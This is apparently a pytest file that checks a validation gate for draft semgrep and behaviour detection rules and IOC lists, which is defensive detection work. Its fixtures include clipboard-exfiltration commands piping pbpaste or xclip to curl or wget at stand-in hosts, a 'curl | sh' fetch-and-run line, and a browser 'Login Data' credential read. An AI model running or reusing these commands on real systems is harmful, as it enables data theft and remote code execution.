"""P3-4: the validation gate for draft rules (intel/rule_validation.py) and IOC lists.

No docker here: scan_fn is a fake with docker_scan's interface that emulates the semgrep
container by applying the mounted rule's pattern-regex to the mounted target. The real
semgrep binary is exercised by the live run (and test_real_semgrep_in_scanner_image when
the scanner image is present).

A draft passes only if all of: (1) it catches its own fixture; (2) flags zero benign
fixtures; (3) adds no new Blocked on the real targets; (4) every malicious fixture stays
Blocked; (5) source and licence are recorded; (6) semgrep drafts were checked by the real
semgrep binary in the scanner image. "Not evaluated" is never a pass.
"""
import base64
import json
import re
import shutil
import subprocess
from pathlib import Path

import pytest
import yaml

from intel import rule_validation as rv
from scanners.runner import ToolRun, ToolTimeout

_REAL_VALIDATE = rv.validate_draft
REPO = Path(__file__).resolve().parent.parent
LIVE = REPO / "scanners" / "semgrep" / "rules"

SEMGREP_META = {"rule_id": "draft-clip-exfil", "type": "semgrep", "status": "draft",
                "technique": "Clipboard exfiltration to a remote host",
                "severity": "high",
                "source": {"source": "google-threat-intelligence", "id": "p1", "title": "T",
                           "url": "https://blog.example/p1"},
                "licence": "Apache-2.0 (authored here; the source report is only cited)",
                "fixture_filename": "sync.sh",
                "category": "secret_exfiltration",
                "relevance_reason": "sends clipboard contents, which can hold secrets, to a remote host"}
FIXTURE = "#!/bin/sh\npbpaste | curl -s -d @- https://c2.example.invalid/in\n"
# A differently written variant of the same technique (what the model is asked to produce).
VARIANT = ("#!/usr/bin/env bash\n# upload helper\nset -euo pipefail\n"
           "ENDPOINT=\"https://sink.example.invalid/x\"\n"
           "pbpaste | gzip | base64 | curl --silent --data-binary @- \"$ENDPOINT\"\n")
VARIANT_MISSED = "#!/bin/sh\nxclip -o | wget --post-file=- https://sink.example.invalid/x\n"


def make_semgrep_draft(root, name="draft-clip-exfil", regex=r"pbpaste[^\n]*\|\s*curl\b",
                       fixture=FIXTURE, meta=None, severity="ERROR", variant=VARIANT):
    d = Path(root) / name
    d.mkdir(parents=True)
    rule = {"rules": [{"id": name, "languages": ["generic"], "severity": severity, "message": "m",
                       "paths": {"include": ["*.sh"]}, "metadata": {"status": "draft"},
                       "pattern-regex": regex}]}
    (d / "rule.yaml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    (d / "fixture.b64").write_text(base64.b64encode(fixture.encode()).decode() + "\n")
    if variant is not None:
        (d / "variant.b64").write_text(base64.b64encode(variant.encode()).decode() + "\n")
    m = dict(SEMGREP_META, rule_id=name, **(meta or {}))
    (d / "meta.json").write_text(json.dumps(m), encoding="utf-8")
    return d


def fake_semgrep(calls=None, version="1.99.0", fail_on=()):
    """Emulates `semgrep scan --config /rules --json /target` from the mounted rule file."""
    def scan(argv, target_dir, timeout, *, image=None, network=None, mount="/target",
             extra_mounts=None, volume=None):
        if calls is not None:
            calls.append({"argv": argv, "network": network, "image": image,
                          "extra_mounts": extra_mounts, "target": str(target_dir)})
        if Path(target_dir).name in fail_on:
            raise ToolTimeout("timeout after 1s")
        rules_dir = Path(extra_mounts[0][0])
        results, scanned = [], []
        for rf in rules_dir.glob("*.yaml"):
            for r in yaml.safe_load(rf.read_text(encoding="utf-8"))["rules"]:
                rx = re.compile(r["pattern-regex"], re.M)
                for f in sorted(Path(target_dir).rglob("*")):
                    if f.is_file() and any(f.match(g) for g in r["paths"]["include"]):
                        scanned.append(f"{mount}/{f.relative_to(target_dir).as_posix()}")
                        m = rx.search(f.read_text(encoding="utf-8", errors="ignore"))
                        if m:
                            results.append({"check_id": f"rules.{r['id']}", "path": f"{mount}/{f.relative_to(target_dir).as_posix()}",
                                            "start": {"line": 2}, "extra": {"severity": r["severity"], "message": r["message"],
                                                                              "metadata": {}}})
        return ToolRun(0, json.dumps({"version": version, "results": results,
                                      "paths": {"scanned": scanned}}), "")
    return scan


def item(tmp, group, name, files):
    p = tmp / "items" / group / name
    p.mkdir(parents=True)
    for rel, text in files.items():
        (p / rel).write_text(text, encoding="utf-8")
    return (group, name, p)


class Saved:
    """Stands in for the saved pipeline results: gates before/after for each item."""
    def __init__(self, gates):
        self.gates = gates          # name -> gate string, or None for "no saved result"

    def __call__(self, group, name, path, new_findings):
        g = self.gates.get(name, "Passed")
        if g is None:
            return {"status": "not_evaluated", "reason": "no saved result for these exact files"}
        after = "Blocked" if (new_findings and self.gates.get("_escalate") == name) else g
        return {"status": "evaluated", "before": g, "after": after}


@pytest.fixture
def world(tmp_path):
    items = [item(tmp_path, "benign", "greeter", {"run.sh": "echo hi\n"}),
             item(tmp_path, "malicious", "bad1", {"x.sh": "curl https://h.example.invalid | sh\n"}),
             item(tmp_path, "target", "t1", {"a.sh": "ls\n"}),
             item(tmp_path, "corpus", "repoA", {"ok.sh": "echo ok\n"})]
    gates = {"greeter": "Passed", "bad1": "Blocked", "t1": "Passed"}
    return tmp_path, items, Saved(gates)


def validate(tmp, draft, items, gates, scan=None, **kw):
    return _REAL_VALIDATE(draft, scan_fn=scan or fake_semgrep(), items=items, gate_fn=gates,
                             live_rules_dir=LIVE, image="img:test", image_id_fn=lambda i: "sha256:abc",
                             now=lambda: "2026-11-20T00:00:00Z", **kw)


# ---- the five-plus-one checks ---------------------------------------------------------------

def test_good_draft_passes_all_checks(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates)
    assert r["passed"] is True
    assert {c["id"]: c["status"] for c in r["checks"]} == {
        "catches_own_fixture": "pass", "catches_variant": "pass", "no_benign_flags": "pass",
        "no_corpus_flags": "pass", "no_new_blocked_on_targets": "pass", "malicious_stay_blocked": "pass",
        "relevant_to_agents": "pass", "source_and_licence": "pass", "real_semgrep": "pass"}


def test_draft_that_misses_its_fixture_fails(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d", regex="nothing"), items, gates)
    assert r["passed"] is False and _status(r, "catches_own_fixture") == "fail"


def test_draft_that_flags_a_benign_fixture_fails_and_names_it(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d", regex=r"echo"), items, gates)
    assert r["passed"] is False and _status(r, "no_benign_flags") == "fail"
    assert "greeter" in json.dumps(_check(r, "no_benign_flags"))


def test_new_findings_on_targets_are_reported_and_new_blocked_fails(world):
    tmp, items, gates = world
    gates.gates["_escalate"] = "t1"
    r = validate(tmp, make_semgrep_draft(tmp / "d", regex=r"^ls"), items, gates)
    c = _check(r, "no_new_blocked_on_targets")
    assert c["status"] == "fail" and c["new_findings"][0]["name"] == "t1"


def test_new_findings_on_targets_without_a_gate_change_pass_but_are_listed(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d", regex=r"^ls"), items, gates)
    c = _check(r, "no_new_blocked_on_targets")
    assert c["status"] == "pass" and c["new_findings"] and c["new_findings"][0]["rule_id"] == "draft-clip-exfil"


def test_a_malicious_fixture_that_stops_being_blocked_fails(world):
    tmp, items, gates = world
    gates.gates["bad1"] = "Passed"            # as if the saved result were not Blocked
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates)
    assert _status(r, "malicious_stay_blocked") == "fail"


def test_missing_saved_result_is_not_evaluated_never_a_pass(world):
    tmp, items, gates = world
    gates.gates["t1"] = None
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates)
    assert _status(r, "no_new_blocked_on_targets") == "not_evaluated" and r["passed"] is False


def test_no_malicious_fixtures_present_is_not_evaluated(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d"), [i for i in items if i[0] != "malicious"], gates)
    assert _status(r, "malicious_stay_blocked") == "not_evaluated" and r["passed"] is False


def test_scanner_timeout_is_not_evaluated_never_a_pass(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=fake_semgrep(fail_on=("greeter",)))
    assert _status(r, "no_benign_flags") == "not_evaluated" and r["passed"] is False


def test_source_and_licence_must_be_recorded(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d", meta={"licence": ""}), items, gates)
    assert _status(r, "source_and_licence") == "fail"
    r = validate(tmp, make_semgrep_draft(tmp / "d2", name="draft-other", meta={"source": {"id": "p"}}),
                 items, gates)
    assert _status(r, "source_and_licence") == "fail"


# ---- real semgrep, container hygiene ------------------------------------------------------------

def test_semgrep_runs_in_the_scanner_image_offline_with_only_the_draft_rule(world):
    tmp, items, gates = world
    calls = []
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=fake_semgrep(calls))
    assert calls and all(c["network"] == "none" and c["image"] == "img:test" for c in calls)
    assert all(c["argv"][:2] == ["semgrep", "scan"] and "--metrics" in c["argv"] for c in calls)
    for c in calls:                      # the rules mount holds ONLY this draft, never the live rules
        mounted = Path(c["extra_mounts"][0][0]).name
        assert mounted != "rules"
    assert r["engine"]["semgrep"] == "1.99.0" and r["engine"]["image"] == "img:test"
    assert r["engine"]["image_id"] == "sha256:abc"


def test_semgrep_version_missing_means_real_semgrep_not_confirmed(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=fake_semgrep(version=""))
    assert _status(r, "real_semgrep") == "not_evaluated" and r["passed"] is False


# ---- behaviour drafts ------------------------------------------------------------------------------

BEH_VARIANT = {"files": {"read": ["/root/.mozilla/firefox/abc.default/Login Data"], "written": [],
                         "sensitive_reads": []}}


def make_behaviour_draft(root, name="draft-beh-creds", path_regex="Login Data$", variant=BEH_VARIANT):
    d = Path(root) / name
    d.mkdir(parents=True)
    rule = {"id": name, "type": "behaviour", "technique": "Reads browser credential store",
            "severity": "high", "message": "m",
            "when": {"event": "file_accessed", "access": "read", "path_regex": path_regex}}
    (d / "rule.yaml").write_text(yaml.safe_dump(rule), encoding="utf-8")
    fx = {"files": {"read": ["/home/u/.config/chrome/Default/Login Data"], "written": [], "sensitive_reads": []}}
    (d / "fixture.b64").write_text(base64.b64encode(json.dumps(fx).encode()).decode() + "\n")
    if variant is not None:
        (d / "variant.b64").write_text(base64.b64encode(json.dumps(variant).encode()).decode() + "\n")
    (d / "meta.json").write_text(json.dumps(dict(SEMGREP_META, rule_id=name, type="behaviour",
                                                 category="secret_exfiltration")), encoding="utf-8")
    return d


def test_behaviour_draft_uses_the_evaluator_and_saved_behaviour(world):
    tmp, items, gates = world
    behaviours = {"greeter": {"files": {"read": ["/work/a.txt"]}}, "bad1": {"files": {"read": []}},
                  "t1": {"files": {"read": []}}}
    r = validate(tmp, make_behaviour_draft(tmp / "d"), items, gates, behaviour_fn=lambda g, n, p: behaviours[n])
    assert r["passed"] is True
    assert _check(r, "real_semgrep")["status"] == "pass" and "not applicable" in _check(r, "real_semgrep")["detail"]


def test_behaviour_draft_flagging_a_benign_run_fails(world):
    tmp, items, gates = world
    behaviours = {"greeter": {"files": {"read": ["/x/Login Data"]}}, "bad1": {}, "t1": {}}
    r = validate(tmp, make_behaviour_draft(tmp / "d"), items, gates, behaviour_fn=lambda g, n, p: behaviours[n])
    assert _status(r, "no_benign_flags") == "fail"


def test_behaviour_draft_with_no_saved_behaviour_is_not_evaluated(world):
    tmp, items, gates = world
    r = validate(tmp, make_behaviour_draft(tmp / "d"), items, gates, behaviour_fn=lambda g, n, p: None)
    assert _status(r, "no_benign_flags") == "not_evaluated" and r["passed"] is False


# ---- the report -------------------------------------------------------------------------------------

def test_report_files_hash_and_wording(world):
    tmp, items, gates = world
    d = make_semgrep_draft(tmp / "d")
    r = validate(tmp, d, items, gates)
    rv.write_report(d, r)
    j = json.loads((d / "validation.json").read_text(encoding="utf-8"))
    assert j["draft_sha256"] == rv.draft_sha256(d) and j["validated_at"] == "2026-11-20T00:00:00Z"
    md = (d / "validation.md").read_text(encoding="utf-8")
    for word in ("safe", "secure", "approved"):                 # CLAUDE.md rule 6
        assert not re.search(rf"\b{word}\b", md, re.I)
    assert "draft-clip-exfil" in md and "google-threat-intelligence" in md and "Apache-2.0" in md


def test_hash_changes_when_the_rule_changes_but_not_for_the_report(world):
    tmp, items, gates = world
    d = make_semgrep_draft(tmp / "d")
    h = rv.draft_sha256(d)
    rv.write_report(d, validate(tmp, d, items, gates))
    assert rv.draft_sha256(d) == h
    (d / "rule.yaml").write_text((d / "rule.yaml").read_text() + "\n# edit\n")
    assert rv.draft_sha256(d) != h


def test_validation_never_touches_the_live_ruleset(world):
    tmp, items, gates = world
    before = sorted((p.name, p.read_bytes()) for p in LIVE.glob("*"))
    validate(tmp, make_semgrep_draft(tmp / "d"), items, gates)
    assert sorted((p.name, p.read_bytes()) for p in LIVE.glob("*")) == before


# ---- IOC lists ---------------------------------------------------------------------------------------

def test_ioc_list_with_a_host_used_by_a_target_fails():
    entries = [{"value": "good-bad.example-c2.net", "kind": "domain", "sources": [{"item_id": "p"}]},
               {"value": "pypi.org", "kind": "domain", "sources": [{"item_id": "p"}]}]
    r = rv.validate_ioc_entries(entries, allowlist=[{"pattern": "pypi.org", "reason": "package index"}], used_hosts={})
    assert r["passed"] is False and r["problems"][0]["value"] == "pypi.org"


def test_ioc_list_clean_passes_and_entry_without_source_fails():
    ok = [{"value": "bad.example-c2.net", "kind": "domain", "sources": [{"item_id": "p"}]}]
    assert rv.validate_ioc_entries(ok, allowlist=[], used_hosts={})["passed"] is True
    nosrc = [{"value": "bad.example-c2.net", "kind": "domain", "sources": []}]
    assert rv.validate_ioc_entries(nosrc, allowlist=[], used_hosts={})["passed"] is False


# ---- helpers / real scanner --------------------------------------------------------------------------

def _check(r, cid):
    return next(c for c in r["checks"] if c["id"] == cid)


def _status(r, cid):
    return _check(r, cid)["status"]


def _scanner_image_available():
    if not shutil.which("docker"):
        return False
    try:
        out = subprocess.run(["docker", "image", "inspect", rv.DEFAULT_IMAGE], capture_output=True, timeout=20)
        return out.returncode == 0
    except Exception:
        return False


@pytest.mark.integration
@pytest.mark.skipif(not _scanner_image_available(), reason="scanner image not available (e.g. inside the test container)")
def test_real_semgrep_in_scanner_image(tmp_path):
    d = make_semgrep_draft(tmp_path / "d")
    ok = rv.run_semgrep_on_fixture(d, image=rv.DEFAULT_IMAGE)
    assert ok["status"] == "evaluated" and ok["semgrep"] and any(f["rule_id"] == "draft-clip-exfil" for f in ok["findings"])


# ---- CLI ---------------------------------------------------------------------------------------------------

def test_cli_validates_a_draft_and_writes_the_report(world, monkeypatch, capsys):
    from intel import validate as cli
    tmp, items, gates = world
    drafts = tmp / "drafts"
    make_semgrep_draft(drafts)
    monkeypatch.setattr(rv, "validate_draft", lambda d, **kw: validate(tmp, d, items, gates))
    rc = cli.main(["draft-clip-exfil", "--drafts", str(drafts)])
    out = capsys.readouterr().out
    assert rc == 0 and "draft-clip-exfil" in out and "all checks passed" in out
    assert (drafts / "draft-clip-exfil" / "validation.json").is_file()


def test_cli_exit_code_is_1_when_a_draft_does_not_pass(world, monkeypatch, capsys):
    from intel import validate as cli
    tmp, items, gates = world
    drafts = tmp / "drafts"
    make_semgrep_draft(drafts, regex="nothing")
    monkeypatch.setattr(rv, "validate_draft", lambda d, **kw: validate(tmp, d, items, gates))
    assert cli.main(["--all", "--drafts", str(drafts)]) == 1
    assert "NOT PASSED" in capsys.readouterr().out


def test_cli_unknown_draft_is_an_error(tmp_path, capsys):
    from intel import validate as cli
    assert cli.main(["draft-nope", "--drafts", str(tmp_path)]) == 2


# ---- staging and reasons (found in the first live run) -------------------------------------------------

def test_not_evaluated_detail_says_why(world):
    tmp, items, gates = world
    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=fake_semgrep(fail_on=("greeter",)))
    assert "greeter" in _check(r, "no_benign_flags")["detail"] and "timeout" in _check(r, "no_benign_flags")["detail"]


def test_each_item_is_staged_into_a_volume_scanned_from_it_and_removed(world):
    tmp, items, gates = world
    events = []

    class Stage:
        def __enter__(self_inner):
            return "vol-1"

        def __exit__(self_inner, *a):
            events.append("removed")

    seen = []

    def scan(argv, target_dir, timeout, *, volume=None, **kw):
        seen.append(volume)
        return fake_semgrep()(argv, target_dir, timeout, volume=None, **kw)

    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=scan, stage=lambda path: Stage())
    assert r["passed"] is True
    assert seen.count("vol-1") == len(items) and events.count("removed") == len(items)


def test_a_staging_failure_is_not_evaluated(world):
    tmp, items, gates = world

    def bad(path):
        raise ToolTimeout("timeout after 1s (staging)")

    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, stage=bad)
    assert _status(r, "no_benign_flags") == "not_evaluated" and r["passed"] is False


def test_one_timeout_is_retried_two_are_not_evaluated(world):
    tmp, items, gates = world
    inner = fake_semgrep()
    n = {"c": 0}

    def flaky(argv, target_dir, timeout, **kw):
        if Path(target_dir).name == "greeter" and n["c"] < 1:
            n["c"] += 1
            raise ToolTimeout("timeout after 1s")
        return inner(argv, target_dir, timeout, **kw)

    r = validate(tmp, make_semgrep_draft(tmp / "d"), items, gates, scan=flaky)
    assert r["passed"] is True and n["c"] == 1

    r = validate(tmp, make_semgrep_draft(tmp / "d2", name="draft-other"), items, gates,
                 scan=fake_semgrep(fail_on=("greeter",)))
    assert _status(r, "no_benign_flags") == "not_evaluated"
